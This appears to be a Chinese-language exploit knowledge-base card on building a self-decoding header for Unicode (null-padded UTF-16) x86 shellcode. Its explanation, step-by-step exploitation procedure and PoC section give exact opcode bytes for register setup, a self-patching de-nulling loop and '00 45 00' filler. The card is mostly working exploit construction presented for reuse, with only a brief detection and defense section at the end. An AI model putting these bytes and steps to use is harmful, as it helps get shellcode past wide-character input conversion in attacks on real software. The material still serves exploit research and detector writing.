---
id: binary-pwn-stack-unicode-shellcode-00-padded-selfdecode-header
title: Unicode shellcode 自解码 header：00 填充成合法宽字符 + add [ebp+0], al（00 45 00）无害填充，自修补 loop 去 00 还原原始 shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: unicode-shellcode-selfdecode-header-00-padded
tags:
- pwn
- stack
- shellcode
- unicode
- self-decoding
- decoder-stub
- x86
- windows
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1468
  verified_at: '2026-12-21T10:36:51+08:00'
  notes: 已对照原文逐字节核对：9 字节去 00 loop、43 00 14 00 88 00 18 00 F7 骨架与 C6 00 xx 自修补顺序、00 45 00 filler、part1 EBX=0/ECX=0x500（6A 00×2/5D/59/BA 00 05 00 41/00 F5）、10+27+5=42 字节 header 与 450 字节载荷说明均一致。dedup 复核：与姊妹卡 cosine 0.9213（likely_duplicate）系同一约束下互补两半（自解码 header vs EAX 自定位），非同链；与 1929 两卡（opcode-set-alignment 0.9088、constant-build-push-ret 0.91）为先后篇互补——前者只给指令集/对齐，本卡给出自修补去 00 的完整 header；与 ascii-to-unicode-seh-venetian-alpha2（0.8753）路线不同；保留。
url: /docs/binary/pwn/stack/binary-pwn-stack-unicode-shellcode-00-padded-selfdecode-header/
draft: false
kb_aliases:
- Unicode shellcode
- 宽字符 shellcode
- UTF-16 shellcode
- 00 填充自解码 header
- add [ebp+0], al 填充
- 自修补解码 loop
- 00 45 00 filler
---

## 一句话结论

把普通 32 位 x86 shellcode 的每个字节后垫一个 `0x00`（变成 `XX 00` 的 UTF-16 合法字节流），前置一个同样“Unicode 化”的 42 字节 header：header 先用 `mov byte [eax],imm8` 加 `inc eax` 把 loop 自身残留的 00 位置修补回可执行 opcode，再用 `inc ebx; mov dl,[eax+2*ebx]; mov [eax+ebx],dl; loop` 循环去掉 00、原地还原原始 shellcode；指令之间的空隙用 3 字节无害指令 `add [ebp+0x0],al`（`00 45 00`）填充，保证每个 2 字节对都是合法 Unicode 字符。

## 原理

- **约束来源**：当输入会经过 ASCII→UTF-16LE 之类宽字符转换（或逐 2 字节的 Unicode 合法性检查）时，单字节指令流会被改写成 `XX 00` 形式（如 `'C'`=0x43 变成 `43 00`）。反过来让载荷“本身就是 Unicode”，就是给每个 shellcode 字节补一个 0x00，进入内存后再在运行时把 0x00 去掉。
- **去 00 的循环**：设 EAX 指向解码区首、EBX 初值 0、ECX=0x500（可处理 1280 字节）：
  ```text
  label:
  43            inc ebx              ; ebx = 1,2,3,...
  8A 14 58      mov dl,[eax+2*ebx]   ; 读 XX 00 流里的“真字节”（偶偏移）
  88 14 18      mov [eax+ebx],dl     ; 写到紧缩后的位置 eax+1, eax+2, ...
  E2 F7         loop label           ; ecx--，回跳
  ```
  源偏移 2k 恒大于目标偏移 k，正向原地搬运不会踩到尚未读取的字节；循环后 `eax+0` 处首字节保持不动，其余字节被紧缩成原始 shellcode。
- **为什么 loop 也要 Unicode 化再自修补**：循环指令序列 `43 8A 14 58 88 14 18 E2 F7` 不是 Unicode 合法字节对；作者把它改写成 `43 00 14 00 88 00 18 00 F7`（不能直接出现的字节换成 00），执行循环前用 `mov byte [eax], imm8`（`C6 00 xx`）把 0x8A、0x58、0x14、0xE2 写回对应 00 位置；每写完一个字节 `inc eax` 两次（每次 `inc eax` 也要配 3 字节 filler）。修补完后 EAX 正好指到 loop 末尾，也就是 Unicode 载荷起点。
- **为什么用 `add [ebp+0x0], al` 作 filler**：单字节指令（如 `inc eax`=0x40）要凑成 Unicode 对就得夹 00，但裸 `00` 不能独立成对；`00 45 00` 解码为 `add [ebp+0x0], al`，既满足 `00 ?? 00` 的对齐结构，又只是给 `[ebp]` 处 dword 加一个 al，不影响流程，是“无害的 3 字节填充”。
- **寄存器初始化怎么做成 Unicode**：`6A 00 push 0; 6A 00 push 0; 5D pop ebx` 得 EBX=0；`59 pop ecx` 得 ECX=0；`BA 00 05 00 41 mov edx,0x41000500` 后 `00 F5 add ch,dh` 把 ch 加上 dh（0x05）得到 ECX=0x00000500——每一步都保持 2 字节对齐的合法 Unicode 形式。
- **规模**：header 三部分按“非 00 字节”计为 10 + 27 + 5 = 42 字节，之后接“Unicode 化”的原始 shellcode；对约 450 字节的 Win32 远程 shellcode 这个开销可接受。
- **前提**：EAX 要指向 loop 第一个 00 字节（定位法见关联卡）；执行区可写（自修补 + 原地解码）；EBP 指向可写无害位置（filler 会写 `[ebp]`）。

## 触发条件

- 载荷要经过 Unicode/宽字符语义的输入通道或校验（ASCII→UTF-16 转换、逐 2 字节字符合法性检查等），普通 shellcode 无法原样送达。
- 32 位 x86 可执行内存（栈或堆）且可写（自修补）。
- 入口处能把 EAX 调到解码区（见关联的自定位卡），并可设置 EBX/ECX。
- EBP 指向可写内存（filler `add [ebp+0x0], al` 会访问它）。

## 利用步骤

1. 准备原始 shellcode（建议 450 字节量级；ECX=0x500 对应 1280 字节预算，可调）。
2. 按 `XX 00` 把原始 shellcode 展开为 Unicode 字节流，放在 header 之后。
3. 拼 header 三段：
   - part1：`6A 00 6A 00 5D 00 45 00 59 00 45 00 BA 00 05 00 41 00 F5`（EBX=0、ECX=0x500）；
   - part2：`C6 00 8A`、`C6 00 58`、`C6 00 14`、`C6 00 E2` 四组自修补，每组之间用 `40 00 45 00 40 00 45 00`（两次 `inc eax`，各带 filler）推进；
   - part3：`43 00 14 00 88 00 18 00 F7`（待修补的 loop 骨架）。
4. 让 EAX 指向 part3 的第一个 00 字节（即 loop 起点 +1）。
5. 执行：part1 初始化 → part2 修补 loop 并把 EAX 推进到 loop 末尾（= Unicode 载荷起点）→ part3 的 loop 以 EAX 为基址原地紧缩去除 00 → 顺序落入已还原的原始 shellcode。

## PoC

原文给出的 header 三段（逐字节；空白分隔的 3 字节组为 `add [ebp+0x0],al` filler）：

```text
; part1：EBX=0, ECX=0x500
6A 00      push 0
6A 00      push 0
5D         pop ebx
00 45 00   add [ebp+0x0], al
59         pop ecx
00 45 00   add [ebp+0x0], al
BA 00 05 00 41   mov edx, 0x41000500
00 F5      add ch, dh            ; ecx = 0x00000500

; part2：自修补 loop 的 4 个 00 位置（每次写完 inc eax ×2）
00 45 00
C6 00 8A   mov byte [eax], 0x8A
00 45 00  40  00 45 00  40  00 45 00
C6 00 58   mov byte [eax], 0x58
00 45 00  40  00 45 00  40  00 45 00
C6 00 14   mov byte [eax], 0x14
00 45 00  40  00 45 00  40  00 45 00
C6 00 E2   mov byte [eax], 0xE2
00 45 00  40  00 45 00  40  00 45 00

; part3：loop 骨架（00 位置将被 part2 修回 8A/58/14/E2）
43 00 14 00 88 00 18 00 F7

; 之后：原始 shellcode 按 XX 00 展开的 Unicode 字节流
```

```text
; 修补后 part3 实际执行：
43          inc ebx
8A 14 58    mov dl, [eax+2*ebx]
88 14 18    mov [eax+ebx], dl
E2 F7       loop $          ; 回跳到 loop 起点（共 9 字节）
```

## 变体与关联

- 关联 [[binary-pwn-stack-unicode-shellcode-eax-position-three-methods]]：本 header 需要 EAX 指向 loop 第一个 00 字节，该卡给出三种自定位法。
- 关联 [[binary-pwn-stack-win32-ascii-to-unicode-seh-venetian-alpha2]]：同为对抗 ASCII→Unicode 转换的载荷；那张卡用 venetian 滑板 + msfvenom alpha2 `--unicode` 自动编码，本卡是手工“00 填充 + 自解码 header”路线。
- 关联 [[binary-pwn-stack-win32-visible-char-custom-decoder-sub-push]]、[[binary-pwn-sandbox-escape-visible-shellcode-manual-construction-tricks]]：同为字符集受限 shellcode 的手工编解码构造。
- 变体：ECX 计数按载荷长度调整；filler 换成其它 `00 ?? 00` 形态且不破坏状态的三字节指令；载荷也可用 `XX 00` 以外的合法对布局（需同步改 loop 的步长指令）。
- 边界：执行区不可写、EBP 不可写、ECX 计数不足以覆盖载荷、或 EAX 无法定位到 loop 首字节时该链失效。

## 检测与防御

- 检测：内存中出现大量 `XX 00` 交替字节流后紧跟对自身代码的 `C6 00 xx` 写入与 `loop` 紧缩循环（执行页同时被写）；大量 `00 45 00` 型对齐序列。
- 防御：W^X（写入后 mprotect 只给 RX）；在 Unicode 转换后反汇编/统计检查并拒绝自修改写码模式；限制对空指令序列的容忍度。
- 缓解：DEP/CFG 使栈不可执行；严格字符集与长度校验。
